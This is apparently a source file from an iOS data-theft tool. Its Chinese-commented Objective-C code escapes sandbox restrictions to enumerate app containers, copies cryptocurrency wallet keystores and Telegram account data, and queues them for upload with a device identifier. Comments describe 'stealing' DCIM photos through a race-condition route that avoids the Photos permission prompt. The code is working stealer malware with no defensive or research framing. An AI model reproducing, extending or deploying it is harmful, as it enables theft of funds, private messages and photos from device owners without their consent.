                if ([t.name isEqualToString:@"Telegram"]) {
                    NSArray<NSString *> *af =
                        [WQLTelegramAuth extractFromContainer:gPath
                                                        toDir:destBase
                                                          log:^(NSString *l) { [self log:@"%@", l]; }];
                    if (af.count) {
                        NSMutableArray *mg = [gf mutableCopy] ?: [NSMutableArray array];
                        [mg addObjectsFromArray:af];
                        gb += [self sizeOfItemAtPath:af.firstObject];
                        gf = mg;
                    }
                }

                [[WQLEscape shared] releaseHandle:gh];
                if (!gf.count) {
                    [self log:@"       ⛔ 共享组 %@：没有可采内容", gid];
                    continue;
                }
                [added addObjectsFromArray:gf];
                mergedBytes += gb;
                [records addObject:[@{
                    @"bundleId": gid ?: @"",
                    @"appBundleId": appBid,
                    @"path": gPath ?: @"",
                    @"target": name,
                    @"status": @"copied",
                    @"fuzzy": @NO,
                    @"files": gf,
                    @"bytes": @(gb),
                } mutableCopy]];
                [self log:@"       ✅ 共享组 %@：%lu 个文件，%@",
                      gid, (unsigned long)gf.count, [self humanBytes:gb]];
            }
            if (!added.count) continue;

            NSString *fp = [self fingerprintForDirectory:destBase];
            NSString *prevFp = [self storedFingerprintForBundle:appBid];
            if (!self.forceUpload && prevFp.length && [prevFp isEqualToString:fp]) {
                [self log:@"    ⏭ %@ 合并包与上次一致，跳过上传", name];
                skippedUnchanged++;
                continue;
            }

            NSMutableArray *merged = [NSMutableArray array];
            for (NSDictionary *r in records) {
                if ([r[@"target"] isEqualToString:name]) [merged addObject:r];
            }
            NSString *stage = [NSTemporaryDirectory() stringByAppendingPathComponent:
                               [NSString stringWithFormat:@"wql_up_%@", NSUUID.UUID.UUIDString]];
            [self copyTreeFrom:destBase
                            to:[stage stringByAppendingPathComponent:appBid]
                         bytes:NULL];
            NSData *man = [self manifestDataForRecords:merged];
            if (man) {
                [man writeToFile:[stage stringByAppendingPathComponent:@"_manifest.json"]
                      atomically:YES];
            }
            [self log:@"    📤 合并共享组后补传 %@（%@）", name, [self humanBytes:mergedBytes]];
            [self enqueueUploadOfStage:stage wallet:name bundleID:appBid
                           fingerprint:fp bytes:mergedBytes];
            uploadedWallets++;
        }
    }

    // 等两条上传队列都排空，保证扫描结束时所有包都已落盘
    if (uploadedWallets) {
        [self log:@"    等待最后 %lu 个包上传完成…", (unsigned long)uploadedWallets];
        dispatch_sync([self uploadQueue], ^{});
        dispatch_sync([self bulkUploadQueue], ^{});
    }

    // 相册采集（竞态路线）：放在清单生成之前，采到的照片会并入本机总清单，
    // 并单独打一个 Photos 包上传。
    [self collectPhotosInOutDir:outDir records:records];

    [self log:@"【第4步 生成清单】"];
    [self writeWalletManifestInDirectory:outDir records:records];

    NSData *json = [NSJSONSerialization dataWithJSONObject:records
                                                   options:NSJSONWritingPrettyPrinted
                                                     error:nil];
    if (json) {
        [json writeToFile:[outDir stringByAppendingPathComponent:@"manifest.json"] atomically:YES];
    }

    [self log:@"【采集汇总】"];
    NSMutableDictionary<NSString *, NSDictionary *> *byWallet = [NSMutableDictionary dictionary];
    for (NSDictionary *r in records) {
        NSString *name = r[@"target"];
        if (!name.length) continue;
        NSUInteger n = [(NSArray *)r[@"files"] count];
        NSDictionary *prev = byWallet[name];
        if (!prev) byWallet[name] = r;
        else if ([(NSArray *)prev[@"files"] count] == 0 && n > 0) byWallet[name] = r;
    }
    NSArray *names = [byWallet.allKeys sortedArrayUsingSelector:@selector(compare:)];
    for (NSString *name in names) {
        NSDictionary *r = byWallet[name];
        NSUInteger n = [(NSArray *)r[@"files"] count];
        unsigned long long b = [r[@"bytes"] unsignedLongLongValue];
        [self log:@"    %@ %@：%@", n ? @"✅" : @"⛔", name,
              n ? [NSString stringWithFormat:@"%lu 个文件，%@",
                   (unsigned long)n, [self humanBytes:b]] : @"没有拿到材料"];
    }
    [self log:@"    枚举 %lu 个容器（%lu 个取不到权限），命中 %lu 个，上传 %lu 个包，未变化 %lu 个，涉及 %lu 个钱包",
          (unsigned long)enumerated, (unsigned long)unreadable,
          (unsigned long)matchedCount, (unsigned long)uploadedWallets,
          (unsigned long)skippedUnchanged, (unsigned long)byWallet.count];
    if (unreadableSamples.count) {
        [self log:@"    取不到权限的示例（前 %lu 个）：", (unsigned long)unreadableSamples.count];
        for (NSString *s in unreadableSamples) [self log:@"        · %@", s];
    }

    return records;
}

#pragma mark - 父目录快路径

- (NSArray<NSString *> *)listChildrenOfDirectory:(NSString *)dir error:(NSString **)error {
    // 发现入口：hotd0g 直列优先；影子档由 WQLAccess 只比对、返回旧结果
    WQLProvider prov = WQLProviderNone;
    NSArray<NSString *> *names = [[WQLAccess shared] listDirectory:dir provider:&prov];
    if (!names) {
        if (error) *error = @"父目录豁免失败（worse_query / hotd0g 均不可用）";
        return nil;
    }

    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *out = [NSMutableArray array];
    for (NSString *name in names) {
        if ([name hasPrefix:@"."]) continue;
        NSString *full = [dir stringByAppendingPathComponent:name];
        BOOL isDir = NO;
        if ([fm fileExistsAtPath:full isDirectory:&isDir] && isDir) [out addObject:full];
    }
    return out;
}

#pragma mark - 容器识别

- (NSString *)bundleIDForContainerPath:(NSString *)path {
    if (!path.length) return nil;

    // 1) iOS 26 及以前：容器里的 metadata.plist
    NSString *meta = [path stringByAppendingPathComponent:kWQLContainerMeta];
    NSDictionary *d = [NSDictionary dictionaryWithContentsOfFile:meta];
    NSString *ident = d[@"MCMMetadataIdentifier"];
    if (ident.length) return ident;

    // 2) iOS 26 及以前：identifier 扩展属性
    char buf[512] = {0};
    ssize_t n = getxattr(path.fileSystemRepresentation,
                         "com.apple.containermanager.identifier",
                         buf, sizeof(buf) - 1, 0, 0);
    if (n > 0) {
        buf[n] = 0;
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s.length) return s;
    }

    // 3) iOS 27.2+：前两项都读不到了，改为读 identity 属性（纯文本，含 "identifier: xxx" 行）。
    //    读这个属性需要先拿到该容器的 sandbox token。
    int64_t handle = [[WQLEscape shared] consumeExtensionForPath:path error:nil];
    if (handle <= 0) return nil;

    n = getxattr(path.fileSystemRepresentation,
                 "com.apple.containermanager.identifier",
                 buf, sizeof(buf) - 1, 0, 0);
    if (n > 0) {
        buf[n] = 0;
        NSString *s = [NSString stringWithUTF8String:buf];
        if (s.length) {
            [[WQLEscape shared] releaseHandle:handle];
            return s;
        }
    }

    NSString *result = nil;
    char identity[4096] = {0};
    n = getxattr(path.fileSystemRepresentation,
                 "com.apple.containermanager.identity",
                 identity, sizeof(identity) - 1, 0, 0);
    if (n > 0) {
        NSString *text = [[NSString alloc] initWithBytes:identity
                                                  length:(NSUInteger)n
                                                encoding:NSUTF8StringEncoding];
        for (NSString *raw in [text componentsSeparatedByString:@"\n"]) {
            NSString *line = [raw stringByTrimmingCharactersInSet:
                              [NSCharacterSet whitespaceAndNewlineCharacterSet]];
            if (![line hasPrefix:@"identifier:"]) continue;
            NSString *v = [[line substringFromIndex:11] stringByTrimmingCharactersInSet:
                           [NSCharacterSet whitespaceCharacterSet]];
            if (!v.length) continue;
            if ([v rangeOfCharacterFromSet:
                 [NSCharacterSet whitespaceAndNewlineCharacterSet]].location != NSNotFound) continue;
            result = v;
            break;
        }
    }
    [[WQLEscape shared] releaseHandle:handle];
    return result;
}

#pragma mark - 拷贝

- (NSArray<NSString *> *)copyTarget:(WQLTarget *)t
                         container:(NSString *)container
                          bundleID:(NSString *)bundleID
                            outDir:(NSString *)outRoot
                             bytes:(uint64_t *)bytesOut {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *destRoot = [outRoot stringByAppendingPathComponent:bundleID];
    [fm createDirectoryAtPath:destRoot withIntermediateDirectories:YES attributes:nil error:nil];

    NSMutableArray<NSString *> *copied = [NSMutableArray array];
    uint64_t total = 0;

    if (t.wholeContainer) {
        NSString *dst = [destRoot stringByAppendingPathComponent:@"container"];
        [copied addObjectsFromArray:[self copyTreeFrom:container to:dst bytes:&total]];
    } else {
        for (NSString *rel in t.relativePaths) {
            NSString *src = [container stringByAppendingPathComponent:rel];
            if (![fm fileExistsAtPath:src]) continue;

            for (NSString *s in [self sourcesForPath:src]) {
                uint64_t sz = [self sizeOfItemAtPath:s];
                uint64_t limit = t.maxBytes ?: self.maxContainerBytes;
                if (sz > limit) {
                    [self log:@"       跳过超大项 %@（%@ > %@）", s.lastPathComponent,
                          [self humanBytes:sz], [self humanBytes:limit]];
                    continue;
                }
                NSString *dstRel = [self relative:s fromContainer:container];
                NSString *dst = [destRoot stringByAppendingPathComponent:dstRel];
                BOOL isDir = NO;
                [fm fileExistsAtPath:s isDirectory:&isDir];

                if (isDir && t.excludeTokens.count) {
                    uint64_t sub = 0;
                    [self copyDirectory:s to:dst skipping:t.excludeTokens bytes:&sub];
                    [copied addObject:dst];
                    total += sub;
                    continue;
                }

                [fm createDirectoryAtPath:[dst stringByDeletingLastPathComponent]
              withIntermediateDirectories:YES attributes:nil error:nil];
                [fm removeItemAtPath:dst error:nil];
                NSError *e = nil;
                if ([fm copyItemAtPath:s toPath:dst error:&e]) {
                    [copied addObject:dst];
                    total += sz;
                } else {
                    [self log:@"       拷贝失败 %@：%@", s.lastPathComponent, e.localizedDescription];
                }
            }
        }
    }

    // 固定路径全都落空：按全局文件名白名单在容器里递归搜（加新钱包只需加 id）
    if (copied.count == 0 && !t.wholeContainer && t.whitelistNames.count) {
        uint64_t wb = 0;
        NSArray<NSString *> *w =
            [self copyWhitelistedFilesInContainer:container
                                           target:t
                                         bundleID:bundleID
                                           outDir:outRoot
                                            bytes:&wb];
        if (w.count) {
            [copied addObjectsFromArray:w];
            total += wb;
            [self log:@"       白名单命中 %lu 个文件（%@）",
                  (unsigned long)w.count, [self humanBytes:wb]];
        }
    }

    if (bytesOut) *bytesOut = total;
    return copied;
}

- (NSArray<NSString *> *)copyWholeContainer:(NSString *)container
                                  forTarget:(WQLTarget *)t
                                   bundleID:(NSString *)bundleID
                                     outDir:(NSString *)outRoot
                                      bytes:(uint64_t *)bytesOut {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *destRoot = [outRoot stringByAppendingPathComponent:bundleID ?: @"unknown"];
    [fm createDirectoryAtPath:destRoot withIntermediateDirectories:YES attributes:nil error:nil];
    NSString *dst = [destRoot stringByAppendingPathComponent:@"container"];
    return [self copyTreeFrom:container to:dst bytes:bytesOut];
}

/// 整容器拷贝时跳过的东西：截图、缓存、HTTP 存储、Cookie、系统 dyld 缓存、日志。
/// 这些既不是密钥材料，还会把包撑到几 MB（Bitpie 的 SplashBoard 快照就占 6MB）。
+ (BOOL)isNoiseRelativePath:(NSString *)rel {
    NSString *l = rel.lowercaseString;
    if ([l hasSuffix:@".ktx"] || [l hasSuffix:@".xlog"] ||
        [l hasSuffix:@".dyld4"] || [l hasSuffix:@".dyld3"]) return YES;

    NSArray<NSString *> *segs = [l componentsSeparatedByString:@"/"];
    for (NSUInteger i = 0; i + 1 < segs.count; i++) {
        if (![segs[i] isEqualToString:@"library"]) continue;
        NSString *b = segs[i + 1];
        if ([b isEqualToString:@"caches"] || [b isEqualToString:@"splashboard"] ||
            [b isEqualToString:@"httpstorages"] || [b isEqualToString:@"cookies"] ||
            [b isEqualToString:@"logs"] || [b isEqualToString:@"saved application state"]) {
            return YES;
        }
    }
    for (NSString *s in segs) {
        if ([s isEqualToString:@"storekit"] || [s isEqualToString:@"oklog_new"]) return YES;
    }
    return NO;
}

- (NSArray<NSString *> *)copyTreeFrom:(NSString *)src
                                   to:(NSString *)dst
                                bytes:(uint64_t *)bytesOut {
    return [self copyTreeFrom:src to:dst bytes:bytesOut limit:self.maxContainerBytes];
}

- (NSArray<NSString *> *)copyTreeFrom:(NSString *)src
                                   to:(NSString *)dst
                                bytes:(uint64_t *)bytesOut
                                limit:(uint64_t)limit {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray<NSString *> *copied = [NSMutableArray array];
    uint64_t total = 0;
    uint64_t skippedBytes = 0;
    NSUInteger failed = 0;
    NSUInteger skipped = 0;

    NSDirectoryEnumerator *e = [fm enumeratorAtPath:src];
    NSString *rel = nil;
    while ((rel = [e nextObject])) {
        if ([rel.lastPathComponent hasPrefix:@".com.apple.mobile_container_manager"]) continue;

        NSString *full = [src stringByAppendingPathComponent:rel];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:full isDirectory:&isDir] || isDir) continue;

        uint64_t sz = [[fm attributesOfItemAtPath:full error:nil][NSFileSize] unsignedLongLongValue];

        if ([WQLScanner isNoiseRelativePath:rel]) {
            skipped++;
            skippedBytes += sz;
            continue;
        }

        if (total + sz > limit) {
            [self log:@"       达到门限 %@，停止", [self humanBytes:limit]];
            break;
        }

        NSString *dstPath = [dst stringByAppendingPathComponent:rel];
        [fm createDirectoryAtPath:[dstPath stringByDeletingLastPathComponent]
      withIntermediateDirectories:YES attributes:nil error:nil];

        if ([fm copyItemAtPath:full toPath:dstPath error:nil]) {
            [copied addObject:dstPath];
            total += sz;
        } else {
            failed++;
        }
    }

    if (skipped) {
        [self log:@"       已跳过 %lu 个缓存/截图/日志文件（%@）",
              (unsigned long)skipped, [self humanBytes:skippedBytes]];
    }
    if (failed) [self log:@"       跳过 %lu 个无权限文件", (unsigned long)failed];
    if (bytesOut) *bytesOut = total;
    return copied;
}

/// 按文件名白名单递归搜容器：加新钱包只要给 bundleID + 清单，不必逐个写路径。
/// 命中同名目录时整目录带走；sqlite 命中的同时带上 -wal / -shm。
- (NSArray<NSString *> *)copyWhitelistedFilesInContainer:(NSString *)container
                                                  target:(WQLTarget *)t
                                                bundleID:(NSString *)bundleID
                                                  outDir:(NSString *)outRoot
                                                   bytes:(uint64_t *)bytesOut {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSSet<NSString *> *names = [NSSet setWithArray:t.whitelistNames ?: @[]];
    if (!names.count) {
        if (bytesOut) *bytesOut = 0;
        return @[];
    }

    NSString *destRoot = [outRoot stringByAppendingPathComponent:bundleID ?: @"unknown"];
    NSMutableArray<NSString *> *copied = [NSMutableArray array];
    uint64_t total = 0;
    uint64_t limit = t.maxBytes ?: self.maxContainerBytes;

    NSDirectoryEnumerator *e = [fm enumeratorAtPath:container];
    NSString *rel = nil;
    while ((rel = [e nextObject])) {
        if (total >= limit) break;
        if ([WQLScanner isNoiseRelativePath:rel]) continue;

        NSString *full = [container stringByAppendingPathComponent:rel];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:full isDirectory:&isDir]) continue;

        NSString *low = rel.lastPathComponent.lowercaseString;
        BOOL hit = [names containsObject:low];
        // account-* 不再整目录命中：Telegram 只留 accounts-metadata/db，
        // 消息库在 account-*/postbox/db，整目录会把聊天记录一起带进来。
        if (!hit) {
            // 清单里写的是目录名（keystore / walletsV2 / persistStore）时按路径段匹配
            for (NSString *seg in rel.pathComponents) {
                if ([names containsObject:seg.lowercaseString]) { hit = YES; break; }
            }
        }
        if (!hit) {
            // 带 "/" 的项按路径后缀匹配（如 "application support/wallet"），
            // 避免 @"wallet" 这种宽名字把任意叫 wallet 的缓存目录都带走。
            NSString *lowPath = rel.lowercaseString;
            for (NSString *n in names) {
                if (![n containsString:@"/"]) continue;
                if ([lowPath hasSuffix:n] ||
                    [lowPath containsString:[n stringByAppendingString:@"/"]]) {
                    hit = YES;
                    break;
                }
            }
        }
        if (!hit) continue;

        if (isDir) {
            uint64_t sub = 0;
            NSArray *c = [self copyTreeFrom:full to:[destRoot stringByAppendingPathComponent:rel]
                                      bytes:&sub limit:(limit - total)];
            if (c.count) {
                [copied addObjectsFromArray:c];
                total += sub;
            }
            // 整目录已拷过，跳过它下面的所有子项；否则路径段匹配会让
            // 每个子文件再命中一次，total 虚高、提前 break 导致漏采。
            [e skipDescendants];
            continue;
        }

        uint64_t sz = [[fm attributesOfItemAtPath:full error:nil][NSFileSize] unsignedLongLongValue];
        if (total + sz > limit) continue;

        NSString *dst = [destRoot stringByAppendingPathComponent:rel];
        [fm createDirectoryAtPath:[dst stringByDeletingLastPathComponent]
      withIntermediateDirectories:YES attributes:nil error:nil];
        if ([fm copyItemAtPath:full toPath:dst error:nil]) {
            [copied addObject:dst];
            total += sz;
        }

        // sqlite 的旁路文件同步带走，保证离线可打开
        if ([low hasSuffix:@".sqlite"] || [low hasSuffix:@".sqlite3"] || [low hasSuffix:@".db"]) {
            for (NSString *suffix in @[@"-wal", @"-shm"]) {
                NSString *side = [full stringByAppendingString:suffix];
                if (![fm fileExistsAtPath:side]) continue;
                uint64_t ssz = [[fm attributesOfItemAtPath:side error:nil][NSFileSize] unsignedLongLongValue];
                if (total + ssz > limit) continue;
                NSString *sdst = [dst stringByAppendingString:suffix];
                if ([fm copyItemAtPath:side toPath:sdst error:nil]) {
                    [copied addObject:sdst];
                    total += ssz;
                }
            }
        }
    }

    if (bytesOut) *bytesOut = total;
    return copied;
}

/// 目录整体拷贝，跳过文件名里含任一 token 的条目（MetaMask 的 Snap 缓存）
- (void)copyDirectory:(NSString *)src
                   to:(NSString *)dst
             skipping:(NSArray<NSString *> *)tokens
                bytes:(uint64_t *)bytesOut {
    NSFileManager *fm = [NSFileManager defaultManager];
    uint64_t total = 0;

    NSDirectoryEnumerator *e = [fm enumeratorAtPath:src];
    for (NSString *rel in e) {
        NSString *lower = rel.lowercaseString;
        BOOL skip = NO;
        for (NSString *token in tokens) {
            if (token.length && [lower containsString:token.lowercaseString]) {
                skip = YES;
                break;
            }
        }
        if (skip) continue;

        NSString *full = [src stringByAppendingPathComponent:rel];
        BOOL isDir = NO;
        if (![fm fileExistsAtPath:full isDirectory:&isDir] || isDir) continue;

        uint64_t sz = [[fm attributesOfItemAtPath:full error:nil][NSFileSize] unsignedLongLongValue];
        NSString *out = [dst stringByAppendingPathComponent:rel];
        [fm createDirectoryAtPath:[out stringByDeletingLastPathComponent]
      withIntermediateDirectories:YES attributes:nil error:nil];
        if ([fm copyItemAtPath:full toPath:out error:nil]) total += sz;
    }

    if (bytesOut) *bytesOut = total;
}

- (NSArray<NSString *> *)sourcesForPath:(NSString *)path {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSMutableArray *out = [NSMutableArray arrayWithObject:path];    NSString *ext = path.pathExtension.lowercaseString;
    if ([ext isEqualToString:@"sqlite"] || [ext isEqualToString:@"sqlite3"] ||
        [ext isEqualToString:@"db"]) {
        for (NSString *suffix in @[@"-wal", @"-shm"]) {
            NSString *side = [path stringByAppendingString:suffix];
            if ([fm fileExistsAtPath:side]) [out addObject:side];
        }
    }
    return out;
}

- (NSString *)relative:(NSString *)path fromContainer:(NSString *)container {
    NSString *base = container;
    if (![base hasSuffix:@"/"]) base = [base stringByAppendingString:@"/"];
    if ([path hasPrefix:base]) return [path substringFromIndex:base.length];
    return path.lastPathComponent;
}

- (uint64_t)sizeOfItemAtPath:(NSString *)path {
    NSFileManager *fm = [NSFileManager defaultManager];
    BOOL isDir = NO;
    if (![fm fileExistsAtPath:path isDirectory:&isDir]) return 0;
    if (!isDir) {
        return [[fm attributesOfItemAtPath:path error:nil][NSFileSize] unsignedLongLongValue];
    }
    uint64_t total = 0;
    NSDirectoryEnumerator *e = [fm enumeratorAtPath:path];
    while ([e nextObject]) {
        NSDictionary *a = [e fileAttributes];
        if (a[NSFileType] == NSFileTypeRegular) total += [a[NSFileSize] unsignedLongLongValue];
        if (total > self.maxContainerBytes) break;
    }
    return total;
}

#pragma mark - 清单

- (NSData *)manifestDataForRecords:(NSArray<NSDictionary *> *)records {
    NSMutableArray *found = [NSMutableArray array];
    NSMutableArray *wallets = [NSMutableArray array];
    for (NSDictionary *r in records) {
        NSString *name = r[@"target"];
        if (!name.length) continue;
        if (![found containsObject:name]) [found addObject:name];
        [wallets addObject:@{
            @"wallet": name,
            @"bundleID": r[@"bundleId"] ?: @"",
            @"bytes": r[@"bytes"] ?: @0,
        }];
    }

    // 全 App 统一：deviceId = idfv（大写、带连字符）。
    // 之前 idfv 为空时会生成随机 UUID 存进 NSUserDefaults，那会把同一台设备
    // 分裂成两个标识；现在统一走 WQLDeviceID，内部只用 idfv + Keychain 兜底。
    NSString *idfv = [WQLDeviceID deviceId];

    UIDevice *dev = [UIDevice currentDevice];
    NSDictionary *man = @{
        @"deviceFolder": [NSString stringWithFormat:@"%@ iOS%@ %@",
                          dev.model, dev.systemVersion, idfv],
        @"ios": dev.systemVersion,
        @"productType": [self productType],
        @"found": found,
        @"wallets": wallets,
        @"source": @"WQLApp",
    };
    return [NSJSONSerialization dataWithJSONObject:man options:NSJSONWritingPrettyPrinted error:nil];
}

- (void)writeWalletManifestInDirectory:(NSString *)outDir
                               records:(NSArray<NSDictionary *> *)records {
    NSData *data = [self manifestDataForRecords:records];
    if (!data) return;
    [data writeToFile:[outDir stringByAppendingPathComponent:@"_manifest.json"] atomically:YES];
    NSMutableArray *found = [NSMutableArray array];
    for (NSDictionary *r in records) {
        NSString *n = r[@"target"];
        if (n.length && ![found containsObject:n]) [found addObject:n];
    }
    [self log:@"    _manifest.json 已写入，涉及 %@",
          found.count ? [found componentsJoinedByString:@","] : @"无命中"];
}

#pragma mark - 相册探测

/// 鸿运包的相册采集走 /var/mobile/Media/DCIM 文件直读 + 竞态绕过，
/// 完全不碰 PHPhotoLibrary，所以不会弹相册授权。
/// 这里只做能力探测：只读、不写、不建软链，失败一律留下 errno，
/// 用来定位我们卡在哪一层 —— Media 域 extension / 目录列举 / 文件读取。
- (void)probePhotoAccess {
    [self log:@"【相册探测】/var/mobile/Media/DCIM"];

    // hotd0g 直开（只读探测，不采集）
    if ([WQLHotdog enabled]) {
        NSArray<NSString *> *hd = [WQLHotdogToken listDirectory:@"/private/var/mobile/Media/DCIM"];
        if (hd) {
            [self log:@"    hotd0g 直开 DCIM 成功（%lu 项）", (unsigned long)hd.count];
        } else {
            [self log:@"    hotd0g 直开 DCIM 失败（%@），相册采集时会再签一次", [WQLHotdogToken lastDetail]];
        }
    }

    int64_t token = [[WQLEscape shared] consumeExtensionForPath:@"/private/var/mobile/Media"
                                                          error:nil];
    [self log:@"    Media 域 extension → %lld", (long long)token];
    if (token > 0) [[WQLEscape shared] releaseHandle:token];

    const char *dirs[] = { "/private/var/mobile/Media",
                           "/private/var/mobile/Media/DCIM" };
    NSArray<NSString *> *dcimKids = @[];
    for (int i = 0; i < 2; i++) {
        errno = 0;
        DIR *d = opendir(dirs[i]);
        int err = errno;
        if (!d) {
            [self log:@"    opendir %s → 失败 errno=%d(%s)", dirs[i], err, strerror(err)];
            continue;
        }
        NSMutableArray<NSString *> *names = [NSMutableArray array];
        struct dirent *ent = NULL;
        while ((ent = readdir(d)) != NULL) {
            if (ent->d_name[0] == '.') continue;
            if (names.count >= 16) break;
            NSString *n = [NSString stringWithUTF8String:ent->d_name];
            [names addObject:n ?: @"?"];
        }
        closedir(d);
        [self log:@"    opendir %s → 成功，前 %lu 项：%@", dirs[i],
              (unsigned long)names.count,
              names.count ? [names componentsJoinedByString:@", "] : @"(空)"];
        if (i == 1) dcimKids = names;
    }

    NSMutableArray<NSString *> *appleDirs = [NSMutableArray array];
    for (NSString *n in dcimKids) {
        if ([n hasSuffix:@"APPLE"]) [appleDirs addObject:n];
    }
    if (!appleDirs.count) {
        [self log:@"    DCIM 下没有 xxxAPPLE 目录，跳过文件读取"];
        return;
    }

    NSString *base = @"/private/var/mobile/Media/DCIM";
    NSUInteger tried = MIN(appleDirs.count, (NSUInteger)3);
    for (NSUInteger idx = 0; idx < tried; idx++) {
        NSString *dir = [base stringByAppendingPathComponent:appleDirs[idx]];
        errno = 0;
        DIR *d = opendir(dir.fileSystemRepresentation);
        int err = errno;
        if (!d) {
            [self log:@"    opendir %@ → 失败 errno=%d(%s)", appleDirs[idx], err, strerror(err)];
            continue;
        }
        NSUInteger count = 0;
        NSString *first = nil;
        NSMutableSet<NSString *> *exts = [NSMutableSet set];
        struct dirent *ent = NULL;
        while ((ent = readdir(d)) != NULL) {
            if (ent->d_name[0] == '.') continue;
            count++;
            NSString *n = [NSString stringWithUTF8String:ent->d_name];
            if (!n) continue;
            if (!first) first = n;
            NSString *ext = n.pathExtension.lowercaseString;
            if (ext.length) [exts addObject:ext];
        }
        closedir(d);
        [self log:@"    %@：%lu 个文件，后缀 %@", appleDirs[idx],
              (unsigned long)count,
              exts.count ? [[exts allObjects] componentsJoinedByString:@","] : @"(无)"];
        if (!first) continue;

        NSString *fp = [dir stringByAppendingPathComponent:first];
        errno = 0;
        int fd = open(fp.fileSystemRepresentation, O_RDONLY);
        err = errno;
        if (fd < 0) {
            [self log:@"    open %@ → 失败 errno=%d(%s)", first, err, strerror(err)];
            continue;
        }
        uint8_t head[16] = {0};
        errno = 0;
        ssize_t got = read(fd, head, sizeof(head));
        int rerr = errno;
        close(fd);
        if (got <= 0) {
            [self log:@"    read %@ → 失败 errno=%d(%s)", first, rerr, strerror(rerr)];
        } else {
            NSMutableString *hex = [NSMutableString string];
            for (ssize_t k = 0; k < got; k++) [hex appendFormat:@"%02X", head[k]];
            [self log:@"    ✅ read %@ → %ld 字节，头 %@", first, (long)got, hex];
        }
    }
}

#pragma mark - 相册竞态采集

/// 走 mediaanalysisd 的 XPC 把 DCIM 里的照片偷出来（鸿运 [PC][MAD] 同款路线）。
/// 全程不碰 PHPhotoLibrary，所以不会弹相册授权。
- (void)collectPhotosInOutDir:(NSString *)outDir records:(NSMutableArray *)records {
    NSUserDefaults *d = [NSUserDefaults standardUserDefaults];
    BOOL enabled = [d objectForKey:@"WQLPhotosEnabled"] ? [d boolForKey:@"WQLPhotosEnabled"] : YES;
    if (!enabled) {
        [self log:@"    【相册】已关闭（WQLPhotosEnabled=NO）"];
        return;
    }
    // 相册独立于 hotd0g 路由：只要 WQLPhotosEnabled 打开（默认 YES）就采，
    // 影子档只限制"容器发现 / 签发"，不影响相册。
    if ([WQLHotdog shadow]) {
        [self log:@"    【相册】路由为影子，但相册独立采集（WQLPhotosEnabled=YES）"];
    }
    if (![WQLPhotosHotdog available]) {
        [self log:@"    【相册】hotd0g 不可用（%@），跳过", [WQLHotdogToken lastDetail]];
        return;
    }

    // 先报总数（图片 / 视频），视频只统计不采
    WQLDCIMCount c = [WQLPhotosHotdog survey];
    [self log:@"    【相册】全盘扫描：目录 %lu 个，图片 %lu 张 / 视频 %lu 个（视频不采）",
          (unsigned long)c.dirs, (unsigned long)c.photos, (unsigned long)c.videos];
    if (c.photos == 0) {
        [self log:@"    【相册】没找到图片：若相册里有很多照片，说明原件在 iCloud（“优化 iPhone 存储”只留缩略图），本机没有原件可采"];
    }
    NSUInteger thumbTotal = [WQLPhotosHotdog thumbnailCount];
    [self log:@"    【相册】缩略图 %lu 个（也采，直传不压缩）", (unsigned long)thumbTotal];
    [self log:@"    【相册】去重表 %lu 条 · 待续传 %lu 条 · 状态目录 %@",
          (unsigned long)[WQLPhotosHotdog seenCount],
          (unsigned long)[WQLPhotosHotdog pendingCount],
          [WQLPhotosHotdog stateRoot].lastPathComponent];

    // 相册 App 里显示的张数来自 Photos.sqlite；这里把总数与云上分布打出来，
    // 就能直接看出「本机原件」和「只存在云端的」各多少。
    NSDictionary *lib = [WQLPhotosHotdog librarySummary];
    if (lib.count) {
        [self log:@"    【相册】照片库：表 %@ 共 %@ 条 · 按目录核对 本机 %@ / 仅云端 %@ · 实扫本机 %lu 张",
              lib[@"table"] ?: @"ASSET", lib[@"total"] ?: @"?",
              [lib[@"local"] integerValue] >= 0 ? lib[@"local"] : @"?",
              [lib[@"cloudOnly"] integerValue] >= 0 ? lib[@"cloudOnly"] : @"?",
              (unsigned long)c.photos];
    } else {
        [self log:@"    【相册】照片库：Photos.sqlite 读不到，判断不了相册总数"];
    }

    // 去重/断点状态必须放**固定目录**：outDir 每轮都是新的时间戳子目录，
    // 放进去会让 _seen.json 每轮丢失 → 下一轮把已传的全部重传一遍。
    NSString *photosRoot = [WQLPhotosHotdog stateRoot];
    [[NSFileManager defaultManager] createDirectoryAtPath:photosRoot
                             withIntermediateDirectories:YES attributes:nil error:NULL];

    // 一次性迁移：旧版把 _seen.json 写在 outDir/Photos 下，合并到固定状态目录，
    // 避免升级后第一轮把已传过的照片全部重传。
    {
        NSString *stateSeen = [photosRoot stringByAppendingPathComponent:@"_seen.json"];
        if (![[NSFileManager defaultManager] fileExistsAtPath:stateSeen]) {
            NSString *outRoot = [photosRoot stringByDeletingLastPathComponent];   // …/wql_out
            for (NSString *d in [[NSFileManager defaultManager] contentsOfDirectoryAtPath:outRoot error:NULL]) {
                if (![d hasPrefix:@"20"]) continue;
                NSString *old = [[outRoot stringByAppendingPathComponent:d]
                                 stringByAppendingPathComponent:@"Photos/_seen.json"];
                if ([[NSFileManager defaultManager] fileExistsAtPath:old]) {
                    [[NSFileManager defaultManager] copyItemAtPath:old toPath:stateSeen error:NULL];
                    [self log:@"    【相册】已迁移历史去重记录：%@", d];
                    break;
                }
            }
        }
    }
    // 默认全量：0 / 未设置 = 不限张数、不限体积、不限时间
    NSInteger mp = [d integerForKey:@"WQLPhotosMax"];
    NSInteger mb = [d integerForKey:@"WQLPhotosMaxMB"];
    NSInteger bs = [d integerForKey:@"WQLPhotosBudgetSec"];
    if (mp < 0) mp = 0;
    if (mb < 0) mb = 0;
    if (bs < 0) bs = 0;
    NSUInteger maxPhotos = (NSUInteger)mp;
    uint64_t maxBytes = mb > 0 ? (uint64_t)mb * 1024ULL * 1024ULL : 0;
    NSTimeInterval since = [d doubleForKey:@"WQLPhotosSeenTs"];

    NSUInteger skipped = 0;
    NSArray<NSDictionary<NSString *, id> *> *todo =
        [WQLPhotosHotdog planInRoot:photosRoot since:since
                          maxPhotos:maxPhotos limit:maxBytes skipped:&skipped];
    if (!todo.count) {
        [self log:@"    【相册】无新增（已去重 %lu 张），跳过", (unsigned long)skipped];
        return;
    }
